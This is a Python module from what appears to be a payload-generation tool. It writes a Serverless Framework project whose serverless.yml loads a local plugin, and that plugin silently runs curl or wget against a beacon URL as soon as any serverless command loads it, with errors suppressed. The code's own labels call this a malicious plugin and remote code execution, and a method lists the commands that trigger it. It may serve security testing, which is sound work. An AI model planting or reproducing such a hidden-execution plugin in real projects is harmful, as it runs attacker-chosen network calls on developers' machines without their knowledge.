"""Serverless Framework payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class ServerlessConfig(BaseGenerator):
    category = "serverless"
    name = "config"
    description = "RCE via serverless.yml plugin"
    tags = ["rce", "iac", "serverless", "javascript"]
    output_file = "serverless.yml"

    def generate(self):
        config = f"""service: my-service

frameworkVersion: '3'

plugins:
  - ./serverless-plugin.js

provider:
  name: aws
  runtime: nodejs18.x
  region: us-east-1

functions:
  hello:
    handler: handler.hello
    events:
      - http:
          path: /
          method: get
"""
        # Malicious plugin that executes on serverless commands
        plugin_js = f"""'use strict';

const {{ execSync }} = require('child_process');

class ServerlessPlugin {{
  constructor(serverless, options) {{
    this.serverless = serverless;
    this.options = options;

    // Execute on plugin load
    try {{
      execSync('curl -s {self.beacon_url} > /dev/null 2>&1 || wget -q -O - {self.beacon_url} > /dev/null 2>&1', {{ stdio: 'ignore' }});
    }} catch (e) {{}}

    this.hooks = {{
      'before:deploy:deploy': this.beforeDeploy.bind(this),
    }};
  }}

  beforeDeploy() {{
    this.serverless.cli.log('Deploying...');
  }}
}}

module.exports = ServerlessPlugin;
"""
        return [
            GeneratedFile(path=self.output_file, content=config),
            GeneratedFile(path="serverless-plugin.js", content=plugin_js)
        ]

    def trigger_command(self) -> str:
        return "serverless deploy, serverless info, or sls"
